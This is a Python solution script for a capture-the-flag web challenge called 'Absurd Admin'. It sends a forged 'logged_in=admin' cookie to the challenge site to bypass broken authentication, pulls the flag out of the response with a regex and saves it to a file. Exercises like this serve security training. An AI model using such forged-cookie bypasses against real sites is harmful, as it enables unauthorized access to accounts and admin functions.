#!/usr/bin/env python3
"""
[CSS CTF 2026] [DEMO] Absurd Admin
Category: Web Exploitation
Vulnerability: Broken Authentication / Insecure Cookie Manipulation (CWE-287 / CWE-565)
Author: r00tK1ngX // DTU_CTF
"""

import requests
import re
import sys

TARGET_URL = "https://first-flag-absurd-admin.netlify.app/"

def exploit():
    print("[*] Target:", TARGET_URL)
    print("[*] Injecting forged cookie: logged_in=admin")
    
    cookies = {"logged_in": "admin"}
    response = requests.get(TARGET_URL, cookies=cookies)
    
    if response.status_code != 200:
        print(f"[-] HTTP Error: {response.status_code}")
        sys.exit(1)
        
    # Extract flag via regex
    flag_match = re.search(r"FirstFlag\{[^}]+\}", response.text)
    if flag_match:
        flag = flag_match.group(0)
        print(f"[+] Flag captured successfully: {flag}")
        with open("flag.txt", "w") as f:
            f.write(flag + "\n")
        return flag
    else:
        print("[-] Flag pattern not found in response body.")
        sys.exit(1)

if __name__ == "__main__":
    exploit()
